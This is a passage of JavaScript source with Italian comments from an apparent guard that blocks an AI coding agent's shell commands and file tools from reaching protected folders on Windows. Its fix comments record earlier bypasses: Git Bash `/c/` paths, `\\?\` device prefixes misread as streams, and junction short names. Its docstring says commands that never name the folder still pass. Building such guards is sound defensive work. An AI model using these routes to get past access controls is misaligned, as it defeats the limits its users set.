  if (piattaforma === 'win32') for (const f of [...forme]) forme.push(senzaCodeDiWindows(f.trim()));
  return [...new Set(forme)];
}

/* 16/12/2026 (giudice, verifica 8.3 giro 2, A25): la lettera del disco è il primo pezzo vero ANCHE dopo `\\?\` o `\\.\`, come in
   `senzaStreamNtfs`; prima `\\?\C:\…\bloccata.\k` diventava `\\?\C\…` (il «C:» letto come uno stream) e il blocco non si vedeva.
   Il prefisso si tiene a parte: `.\C:x` (lo stream «x» del file «C») resta tagliato come prima. */
const senzaCodeDiWindows = (forma) => {
  const prefisso = /^[\\/]{2}[?.][\\/]/u.exec(forma)?.[0] ?? '';
  return prefisso + forma.slice(prefisso.length).split(/([\\/])/u).map((pezzo, i) => {
    if (pezzo === '.' || pezzo === '..') return pezzo;
    const disco = i === 0 ? (/^[A-Za-z]:/u.exec(pezzo)?.[0] ?? '') : ''; // come `segmentiDi`: `C:` non è uno stream
    return disco + pezzo.slice(disco.length).replace(/:.*$/su, '').replace(/[. ]+$/u, '');
  }).join('');
};

function bloccataInUnaForma(forma, { cartella, radici, realpathFn, luoghi = null }) {
  const grezzo = percorsoLinuxNormalizzato(forma);
  const linux = /^\/mnt\/[A-Za-z](\/|$)/u.test(grezzo);
  const conCartella = typeof cartella === 'string' && cartella !== '';
  /* ⛔ 12/11/2026, giro 2: su Windows tutti i posti in cui la forma può aprirsi (`postiPossibili`), e su OGNUNO nome e percorso
     vero. `\cartella\file` senza disco: la cartella della sessione, il disco del processo come la 0.2.1 e, per un comando, i dischi
     che il comando nomina (NON il disco di ogni cartella bloccata, sempre: con `D:\` bloccata rifiutava `dir /s` e ogni `/c/…`).
     `/c/…` ha anche la lettura di Git Bash (`c:\…`, `lettureDelDisco`): prima `bash -c "cat /c/…/bloccata/…"` passava. E le
     grafie dello stesso disco scritte per esteso (`\\?\C:\…`, `\\localhost\C$\…`) si riportano a `C:\…`. Senza la cartella (il
     servente della casa Linux, il remoto) vale l'assoluto com'è. Fuori da Windows la lettura è una, quella di sempre. */
  let posti;
  /* `\\?\…` e `\\.\…`: la 0.2.1 non sapeva dire dove portano e rispondeva «irrisolvibile» (un attrezzo dei file è rifiutato). Ora
     il posto si riconosce (un comando che nomina così una cartella bloccata è rifiutato), ma dove non si trova niente la risposta
     resta quella: mai un rifiuto in meno della 0.2.1. */
  const prefissoDiDispositivo = process.platform === 'win32' && /^[\\/]{2}[?.][\\/]/u.test(grezzo);
  if (linux) posti = [grezzo];
  else if (process.platform === 'win32') {
    posti = [];
    for (const lettura of lettureDelDisco(comeDiscoLocale(grezzo))) {
      const diQuesta = postiPossibili(lettura, { cartella, luoghi });
      if (diQuesta.length === 0) return { radice: radici[0], irrisolvibile: true };
      for (const p of diQuesta) if (!posti.includes(p)) posti.push(p);
    }
  } else if (isAbsolute(grezzo)) posti = [risolvi(grezzo)];
  else if (conCartella) posti = [risolvi(cartella, grezzo)];
  else return { radice: radici[0], irrisolvibile: true };
  const perNome = radici.find((r) => posti.some((p) => dentroOUguale(p, r)));
  if (perNome) return { radice: perNome };
  if (linux) return null; // a parole soltanto, come la casa Linux fa per la rete
  /* Cura 130: anche la radice bloccata si confronta col suo percorso vero (scritta `C:\Users\RUNNER~1\…` una giunzione passava); una
     radice che non si prova chiude, per gli attrezzi dei file e per i comandi */
  const vere = radici.map((r) => radiceBloccataVera(r, realpathFn));
  if (vere.includes(null)) return { radice: radici[vere.indexOf(null)] };
  const radiceDi = (vero) => radici.find((r, i) => dentroOUguale(vero, r) || dentroOUguale(vero, vere[i]));
  for (const [indice, assoluto] of posti.entries()) {
    let vero;
    /* il primo posto è quello di sempre: se il suo percorso vero non si sa dire si rifiuta; un posto in più che non si risolve si salta */
    try { vero = percorsoRealeAncheSeManca(assoluto, realpathFn, [cartella]); } catch { if (indice === 0) return { radice: radici[0], irrisolvibile: true }; continue; }
    const perVero = radiceDi(vero);
    if (perVero) return { radice: perVero };
  }
  if (prefissoDiDispositivo) {
    /* la domanda della 0.2.1, tale e quale, sulla grafia com'è scritta */
    let vero;
    try { vero = percorsoRealeAncheSeManca(risolvi(grezzo), realpathFn, [cartella]); } catch { return { radice: radici[0], irrisolvibile: true }; }
    const perVero = radiceDi(vero);
    if (perVero) return { radice: perVero };
  }
  return null;
}

/**
 * La cartella bloccata che un comando di shell NOMINA (`{ radice }`), o `null`. ⛔ È un innesco, non un confinamento: un comando che ci
 * arriva senza nominarla (`grep -r` da una cartella sopra, uno script che apre i file da sé) non si ferma — Claude Code ha lo stesso
 * limite e lo dice («they don't apply to … arbitrary subprocesses»); la cura sarebbe una sandbox. La frase per la persona lo dichiara.
 */
export function comandoNominaUnaBloccata(comando, { cartella, bloccati, realpathFn = realpathVero } = {}) {
  if (!Array.isArray(bloccati) || !bloccati.some((b) => typeof b === 'string' && b !== '')) return null;
  /* giro 2: i dischi che il comando nomina (`X: && …`, `cd /d X:\`, `pushd`, `Set-Location`), una volta per comando */
  const luoghi = luoghiDelComando(comando, { cartella });
  for (const pezzo of pezziDelComando(comando)) {
    if (pezzo.startsWith('-') && !pezzo.includes('=')) continue;
    if (!/[\\/.]|^[A-Za-z]:/u.test(pezzo) && !(typeof cartella === 'string' && esisteSync(risolvi(cartella, pezzo)))) continue;
    const esito = bloccataDaUnPezzo(pezzo, { cartella, bloccati, realpathFn }, luoghi);
    if (esito && !esito.irrisolvibile) return { radice: esito.radice };
  }
  return null;
}
